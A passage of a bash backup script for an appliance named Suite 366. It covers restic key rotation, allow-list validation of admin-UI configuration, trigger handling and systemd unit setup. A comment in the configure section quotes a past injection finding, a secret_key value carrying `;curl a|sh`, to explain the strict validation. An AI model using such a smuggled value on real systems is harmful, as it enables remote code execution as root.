  if [[ -n "$why" ]]; then
    ROT_STEP="deleting_old"
    rotation_set_failed "the old repository was NOT deleted: $why"
    write_state_json
    warn "$ROT_ERROR"
    return 1
  fi
  log "Destroying the old repository $(redact_repo "$ROT_OLD_REPO")"
  if ! shred_repo "$ROT_OLD_REPO" "$PREV_PASS_FILE"; then
    ROT_STEP="deleting_old"
    rotation_set_failed "the old repository could not be deleted yet (destination unreachable?) — retried after each backup"
    write_state_json
    warn "$ROT_ERROR"
    return 1
  fi
  rm -f -- "$PREV_PASS_FILE"
  ROT_STATUS="idle"; ROT_STEP=""; ROT_ERROR=""; ROT_FINISHED="$(now_utc)"
  ROT_OLD_REPO=""; ROT_NEW_REPO=""
  save_rotation_state
  write_state_json
  log "Old repository destroyed — the previous key no longer opens anything."
}

do_rotate_key() { # do_rotate_key REQUESTED_BY
  local by="${1:-unknown}" old new ids n got started
  ensure_backup_dir
  load_previous_state
  case "$ROT_STATUS" in
    running|deleting)
      die "a key rotation is already in progress (step: ${ROT_STEP:-?})." ;;
    awaiting_ack)
      die "the new key of the last rotation is not confirmed yet — confirm it in the app first (the old repository is destroyed then)." ;;
  esac
  # The same lock as a backup run: a rotation reads the whole repository, and
  # a run writing into it meanwhile would be a snapshot the copy misses.
  exec 9>"$LOCK_FILE"
  if ! flock -n 9; then
    [[ "$ROT_STATUS" == "failed" && "$ROT_STEP" == "deleting_old" ]] \
      && die "a backup is running — start the rotation again when it has finished."
    rotation_refuse "a backup is running — start the rotation again when it has finished"
  fi
  # The previous rotation's old repository first: a second set of retired
  # keys and repositories is not something to accumulate.
  if [[ "$ROT_STATUS" == "failed" && "$ROT_STEP" == "deleting_old" ]]; then
    delete_old_repository \
      || die "the previous rotation's old repository is still not deleted — a new rotation waits until it is."
  fi
  configured || rotation_refuse "backups are not configured on this appliance"
  [[ -x "$RESTIC_BIN" ]] || rotation_refuse "restic is missing at $RESTIC_BIN"
  have openssl || rotation_refuse "openssl is missing — no key can be generated"
  have python3 || rotation_refuse "python3 is missing"
  # Leftovers of an earlier, abandoned attempt. A previous key with no pending
  # deletion may still be the only key to something: set aside, not deleted.
  rm -f -- "$NEXT_PASS_FILE"
  if [[ -e "$PREV_PASS_FILE" ]]; then
    mv -fT -- "$PREV_PASS_FILE" "$PREV_PASS_FILE.$(date -u +%Y%m%dT%H%M%SZ)"
    warn "an earlier previous key was set aside next to repo.pass — nothing pending uses it."
  fi

  old="$BACKUP_REPO"
  new="$(repo_base "$old")/key-$(date -u +%Y%m%dT%H%M%SZ)"
  # Two rotations within the same second would name the same place.
  if [[ "$new" == "$old" ]]; then
    sleep 1
    new="$(repo_base "$old")/key-$(date -u +%Y%m%dT%H%M%SZ)"
  fi
  valid_repo "$new" || rotation_refuse "no new repository location can be derived from $(redact_repo "$old")"

  ROT_STATUS="running"; ROT_STEP="copying"; ROT_STARTED="$(now_utc)"; ROT_FINISHED=""
  ROT_ERROR=""; ROT_BY="$by"; ROT_SNAPSHOTS=0; ROT_OLD_REPO="$old"; ROT_NEW_REPO="$new"
  save_rotation_state
  write_state_json
  trap rotation_on_exit EXIT
  log "Rotating the repository key (requested by $by)"
  restic_env

  ids="$(res_at "$old" "$PASS_FILE" snapshots --json 2>/dev/null | snapshot_ids)" \
    || rot_fail "the repository in use does not open with the key in use"
  n="$(wc -w <<<"$ids")"
  ( umask 077; openssl rand -base64 32 > "$NEXT_PASS_FILE" ) \
    || rot_fail "no new key could be generated"
  info "new repository: $(redact_repo "$new")"
  res_from "$old" "$PASS_FILE" "$new" "$NEXT_PASS_FILE" init --copy-chunker-params >/dev/null \
    || rot_fail "the new repository could not be created at the destination"
  info "copying $n snapshot(s), re-encrypted with the new key — the whole repository is read and written again"
  res_from "$old" "$PASS_FILE" "$new" "$NEXT_PASS_FILE" copy \
    || rot_fail "copying the snapshots into the new repository failed"

  ROT_STEP="verifying"
  save_rotation_state
  write_state_json
  got="$(res_at "$new" "$NEXT_PASS_FILE" snapshots --json 2>/dev/null | snapshot_ids | wc -w)" || got="?"
  [[ "$got" == "$n" ]] || rot_fail "the new repository holds ${got} snapshot(s), not $n"
  res_at "$new" "$NEXT_PASS_FILE" check >/dev/null 2>&1 \
    || rot_fail "restic check found errors in the new repository"
  ROT_SNAPSHOTS="$n"
  # A real backup into the new repository, with the new key, before anything
  # is switched: the proof that destination, credentials and key agree. The
  # components read the repository from the environment, not from the globals.
  info "proof run: a full backup into the new repository, with the new key"
  started="$(now_utc)"
  export RESTIC_REPOSITORY="$new" RESTIC_PASSWORD_FILE="$NEXT_PASS_FILE"
  run_components
  (( ${#RUN_FAILED[@]} == 0 )) \
    || rot_fail "the first backup into the new repository failed (${RUN_FAILED[*]})"

  ROT_STEP="switching"
  save_rotation_state
  rotation_commit
  trap - EXIT
  restic_env
  collect_snapshots
  STATE_REPO_SIZE="$(res stats --mode raw-data 2>/dev/null | sed -n 's/.*Total Size: *//p' | head -1)"
  STATE_STARTED="$started"; STATE_FINISHED="$(now_utc)"; STATE_STATUS="success"; STATE_ERROR=""
  write_state_json
  log "Key rotated: $n snapshot(s) re-encrypted; the new repository is in use."
  warn "The new key is shown ONCE, in the app. The old repository and the old key"
  warn "  are destroyed when an administrator confirms the new key is stored."
}

# --- configure (from the admin UI) ----------------------------------------------
# The app drops a JSON payload; we validate it and own the write. Four rules
# make this safe enough to expose in a UI:
#
#   • EVERY field is checked against an allow-list rather than sanitised — the
#     repository against the restic backends, the credentials and the region
#     against the character classes their providers use. They end up in a file
#     root reads and in environment variables of a root process, and "looks
#     harmless" is not a security property. The review that prompted this found
#     only the repository was checked: `"secret_key": "x;curl a|sh"` went into
#     backup.env unquoted, and backup.env was `source`d by root at the next run;
#   • the encryption key is NEVER regenerated here. A new key silently orphans
#     every existing snapshot, and the customer's copy of the old one becomes
#     the only way to read backups that no longer accumulate;
#   • the payload is moved out of the shared directory before anything else
#     (consume_trigger), so a credential does not sit where the app can read
#     it for longer than one systemd tick — and so the pod cannot swap the file
#     between the check and the read;
#   • backup.env is written with the validated values only, and read back key
#     by key (load_backup_env) — never sourced, here or anywhere else.

valid_repo() { # valid_repo STRING
  local r="$1"
  # No shell metacharacters, no whitespace: this becomes RESTIC_REPOSITORY for a
  # root process.
  [[ "$r" =~ ^[A-Za-z0-9._:/@+-]{1,1024}$ ]] || return 1
  case "$r" in
    s3:*|b2:*|azure:*|gs:*|swift:*|rest:*|sftp:*|rclone:*) return 0 ;;
    /*) return 0 ;;   # a local path or a mounted NAS
    *) return 1 ;;
  esac
}

# S3 access keys and secrets (AWS, Scaleway, MinIO, Backblaze): base64-ish plus
# the few punctuation marks providers use. No space, no quote, no `$`, no `;`.
valid_credential() { # valid_credential STRING
  [[ "$1" =~ ^[A-Za-z0-9/+=._-]{1,128}$ ]]
}
valid_region() { # valid_region STRING
  [[ "$1" =~ ^[a-z0-9-]{1,32}$ ]]
}
# `requested_by` is an e-mail address or a user id, and it is only ever logged
# and written into a comment line — but a comment is one line only as long as
# the value cannot carry a newline or a `#`-ending trick, so it is bounded too.
valid_requester() { # valid_requester STRING
  [[ "$1" =~ ^[A-Za-z0-9@._+-]{1,128}$ ]]
}

# Plain KEY=value lines, written atomically in the private directory. Plain is
# enough BECAUSE every value was validated (or came out of this same file):
# there is no quoting layer to get wrong, and load_backup_env does no
# unquoting beyond a hand-edit's outer quotes.
write_backup_env() { # write_backup_env REPO ACCESS SECRET REGION KEEP_D KEEP_W KEEP_M SCHEDULE BY
  local tmp
  tmp="$(mktemp "$PRIVATE_DIR/backup.env.XXXXXX")"
  {
    printf '# Suite 366 backup destination + retention.\n'
    printf '# Written by backup.sh from an admin-UI request at %s (by %s).\n' "$(now_utc)" "$9"
    printf '# 0600 — carries credentials. Read key by key by backup.sh, never sourced.\n'
    printf '%s=%s\n' \
      BACKUP_REPO "$1" \
      BACKUP_S3_ACCESS_KEY "$2" \
      BACKUP_S3_SECRET_KEY "$3" \
      BACKUP_S3_REGION "$4" \
      BACKUP_KEEP_DAILY "$5" \
      BACKUP_KEEP_WEEKLY "$6" \
      BACKUP_KEEP_MONTHLY "$7" \
      BACKUP_SCHEDULE "$8" \
      NAMESPACE "$NAMESPACE" \
      KUBECONFIG_PATH "$KUBECONFIG_PATH" \
      RESTIC_BIN "$RESTIC_BIN"
  } > "$tmp"
  chmod 0600 "$tmp"
  mv -fT -- "$tmp" "$BACKUP_ENV"
}

# Reject with a reason that reaches the UI (state.json) AND the journal, and
# leave backup.env exactly as it was. The offending value is NOT echoed into
# state.json: that file is world-readable, and what was refused may be a
# credential someone pasted into the wrong field.
reject_configure() { # reject_configure FIELD WHY
  # load_previous_state FIRST: it reads the last error back, and called after
  # the assignment it silently replaced the reason with last night's.
  load_previous_state
  STATE_ERROR="rejected: $1 $2"
  write_state_json
  die "refusing the configuration: $1 $2 — nothing was changed."
}

do_configure() {
  ensure_backup_dir
  local payload_file payload
  payload_file="$(consume_trigger configure)" \
    || die "no configuration payload at $BACKUP_DIR/configure-requested."
  payload="$(cat "$payload_file")"
  rm -f -- "$payload_file"

  local repo access secret region keep_d keep_w keep_m sched by
  repo="$(json_get repository   <<<"$payload")"
  access="$(json_get access_key <<<"$payload")"
  secret="$(json_get secret_key <<<"$payload")"
  region="$(json_get region     <<<"$payload")"
  sched="$(json_get schedule    <<<"$payload")"
  by="$(json_get requested_by   <<<"$payload")"
  keep_d="$(json_get_num keep_daily   <<<"$payload")"
  keep_w="$(json_get_num keep_weekly  <<<"$payload")"
  keep_m="$(json_get_num keep_monthly <<<"$payload")"

  valid_requester "$by" || by="unknown"
  log "Configuring the backup destination (requested by $by)"
  # A rotation holds two repositories and two keys until the old pair is
  # destroyed; moving the destination underneath it would strand one of them.
  case "$ROT_STATUS" in
    running|awaiting_ack|deleting)
      reject_configure rotation "is in progress — confirm the new key (or let the rotation finish) first" ;;
  esac
  valid_repo "$repo" \
    || reject_configure repository "is not a supported restic repository (expected s3:/b2:/azure:/gs:/swift:/rest:/sftp:/rclone: or an absolute path)"
  # An empty credential means "keep the one already configured" — the UI shows
  # a masked field and must not have to round-trip a credential to change a
  # schedule. A NON-empty one is accepted only when it is shaped like one.
  [[ -z "$access" ]] || valid_credential "$access" \
    || reject_configure access_key "contains characters an S3 access key never has"
  [[ -z "$secret" ]] || valid_credential "$secret" \
    || reject_configure secret_key "contains characters an S3 secret key never has"
  [[ -z "$region" ]] || valid_region "$region" \
    || reject_configure region "is not a region name (lowercase letters, digits, dashes)"
  [[ "$sched" =~ ^[0-2][0-9]:[0-5][0-9]$ ]] || sched="$BACKUP_SCHEDULE"
  # json_get_num only ever yields digits; the bound keeps the number inside
  # what bash arithmetic and restic's --keep-* accept.
  [[ "$keep_d" =~ ^[0-9]{1,6}$ ]] || keep_d="$BACKUP_KEEP_DAILY"
  [[ "$keep_w" =~ ^[0-9]{1,6}$ ]] || keep_w="$BACKUP_KEEP_WEEKLY"
  [[ "$keep_m" =~ ^[0-9]{1,6}$ ]] || keep_m="$BACKUP_KEEP_MONTHLY"
  # Retaining nothing would let the first prune delete every snapshot.
  (( keep_d < 1 )) && keep_d=1

  [[ -z "$access" ]] && access="$BACKUP_S3_ACCESS_KEY"
  [[ -z "$secret" ]] && secret="$BACKUP_S3_SECRET_KEY"
  [[ -z "$region" ]] && region="$BACKUP_S3_REGION"
  # The stored values came out of backup.env, which an operator may edit by
  # hand. They are written back as they are: the file is never executed, so
  # nothing in them can run — but they must stay one line each, or the next
  # key-by-key read would split them.
  local kept
  for kept in "$access" "$secret" "$region"; do
    [[ "$kept" != *$'\n'* ]] || reject_configure backup.env "holds a stored value spanning several lines"
  done

  # A destination with no key cannot back up anything, and the admin standing
  # in front of the UI right now is the only person who will ever be offered
  # this key.
  ensure_key "$by" || warn "no repository key — backups will not run until one exists."

  local previous="$BACKUP_REPO"
  write_backup_env "$repo" "$access" "$secret" "$region" "$keep_d" "$keep_w" "$keep_m" "$sched" "$by"
  info "destination: $(redact_repo "$repo")"
  if [[ -n "$previous" && "$previous" != "$repo" ]]; then
    warn "the destination CHANGED (was $(redact_repo "$previous"))."
    warn "  Snapshots already at the old location are not moved and not deleted;"
    warn "  they simply stop accumulating. The encryption key is unchanged, so"
    warn "  they remain readable from there."
  fi

  # Re-read (key by key), re-arm (the schedule may have moved), then prove it works.
  load_backup_env
  BACKUP_SCHEDULE="$sched"
  install_units

  # Create the repository before testing it. A destination an admin has just
  # chosen is almost always empty, and `test` on an empty one reports "wrong
  # credentials, wrong key, or unreachable" — which is false on all three
  # counts and sends them to re-check an S3 key that was correct. Failing here
  # instead says "restic init failed", which is the true problem.
  do_init
  do_test
}

# One entry point for every trigger the app can drop, so there is one place that
# consumes the file and one place that records the outcome.
handle_trigger() { # handle_trigger KIND
  local kind="${1:-}" f by="unknown"
  case "$kind" in
    configure) do_configure; return ;;
    rotate-key)
      # Required, unlike run/test: the request names who asked, and a unit
      # started by hand with no request is not one.
      f="$(consume_trigger rotate-key)" || die "no request at $BACKUP_DIR/rotate-key-requested."
      by="$(json_get requested_by < "$f")"
      rm -f -- "$f"
      valid_requester "$by" || by="unknown"
      do_rotate_key "$by"
      return ;;
    run|test|ack-key) ;;
    *) die "unknown trigger '$kind' (use: run | test | configure | ack-key | rotate-key)" ;;
  esac
  # These three carry no payload: the file is consumed (moved out of the
  # shared directory, whatever it is — a symlink or a directory would otherwise
  # survive `rm -f` and keep the .path unit firing) and never read.
  if f="$(consume_trigger "$kind")"; then rm -f -- "$f"; fi
  case "$kind" in
    run)     do_run ;;
    test)    do_test ;;
    ack-key) do_ack_key ;;
  esac
}

# --- install-units ------------------------------------------------------------
# Written inline so $DATA_DIR is baked in, same as the update timer. No
# EnvironmentFile= any more: the agent reads backup.env itself (load_backup_env),
# and a unit that parsed a credentials file into the service's environment was
# a second reader of a file that is now meant to have exactly one.
install_units() {
  ensure_backup_dir
  mkdir -p "$SYSTEMD_DIR"
  cat > "$SYSTEMD_DIR/suite366-backup.service" <<EOF
[Unit]
Description=Suite 366 — appliance backup (restic)
After=network-online.target k3s.service
Wants=network-online.target

[Service]
Type=oneshot
Environment=DATA_DIR=$DATA_DIR
ExecStart=$DATA_DIR/backup.sh run
# The repository is remote and the box is a single node: a run that hangs on a
# dead endpoint must not still be holding the lock at the next tick.
TimeoutStartSec=6h
Nice=10
IOSchedulingClass=idle
EOF

  cat > "$SYSTEMD_DIR/suite366-backup.timer" <<EOF
[Unit]
Description=Suite 366 — nightly backup

[Timer]
OnCalendar=*-*-* $BACKUP_SCHEDULE:00
RandomizedDelaySec=900
Persistent=true

[Install]
WantedBy=timers.target
EOF

  # App-trigger units. Same shape as update.sh's: a .path watching for a file the
  # pod drops, a oneshot that consumes it. `configure` gets its own pair rather
  # than a generic "do what the payload says" unit, so the systemd unit name in
  # the journal says which privileged action was requested.
  local kind timeout extra
  for kind in run test configure ack-key rotate-key; do
    timeout=6h; extra=""
    # A rotation reads and rewrites the whole repository: as long as it takes,
    # at the same low priority as the nightly run.
    if [[ "$kind" == "rotate-key" ]]; then
      timeout=24h; extra=$'Nice=10\nIOSchedulingClass=idle'
    fi
    cat > "$SYSTEMD_DIR/suite366-backup-$kind.service" <<EOF
[Unit]
Description=Suite 366 — backup $kind (requested from the app)
After=network-online.target k3s.service
Wants=network-online.target

[Service]
Type=oneshot
Environment=DATA_DIR=$DATA_DIR
ExecStart=$DATA_DIR/backup.sh handle-trigger $kind
TimeoutStartSec=$timeout
$extra
EOF
    cat > "$SYSTEMD_DIR/suite366-backup-$kind.path" <<EOF
[Unit]
Description=Suite 366 — watch for backup $kind requests from the app

[Path]
PathExists=$BACKUP_DIR/$kind-requested

[Install]
WantedBy=multi-user.target
EOF
  done

  systemctl daemon-reload
  systemctl enable suite366-backup.timer >/dev/null 2>&1 \
    || warn "could not enable suite366-backup.timer (systemd offline?)."
  systemctl start suite366-backup.timer >/dev/null 2>&1 || true
  systemctl enable --now suite366-backup-run.path suite366-backup-test.path \
      suite366-backup-configure.path suite366-backup-ack-key.path \
      suite366-backup-rotate-key.path >/dev/null 2>&1 \
    || warn "could not enable the backup trigger units (systemd offline?)."
  info "backup timer armed (daily at $BACKUP_SCHEDULE, +up to 15 min jitter)."
  info "app triggers armed (watching $BACKUP_DIR)."
}

# A rotation that died half-way leaves repo.pass and backup.env possibly out of
# step: settled before anything reads either. Not for status / install-units,
# which touch neither.
case "$MODE" in
  status|install-units) ;;
  *) settle_rotation ;;
esac

case "$MODE" in
  init)          do_init ;;
  run)           do_run ;;
  test)          do_test ;;
  prune)         do_prune ;;
  snapshots)     do_snapshots ;;
  restore)       do_restore "$@" ;;
  configure)     do_configure ;;
  ack-key)       do_ack_key ;;
  rotate-key)
    rk_by="${SUDO_USER:-root}"
    valid_requester "$rk_by" || rk_by="root"
    do_rotate_key "$rk_by (command line)" ;;
  handle-trigger) handle_trigger "${2:-}" ;;
  status)        do_status ;;
  install-units) install_units ;;
  *) die "Unknown mode '$MODE' (use: init | run | test | prune | snapshots | restore | configure | ack-key | rotate-key | handle-trigger KIND | status | install-units)" ;;
esac
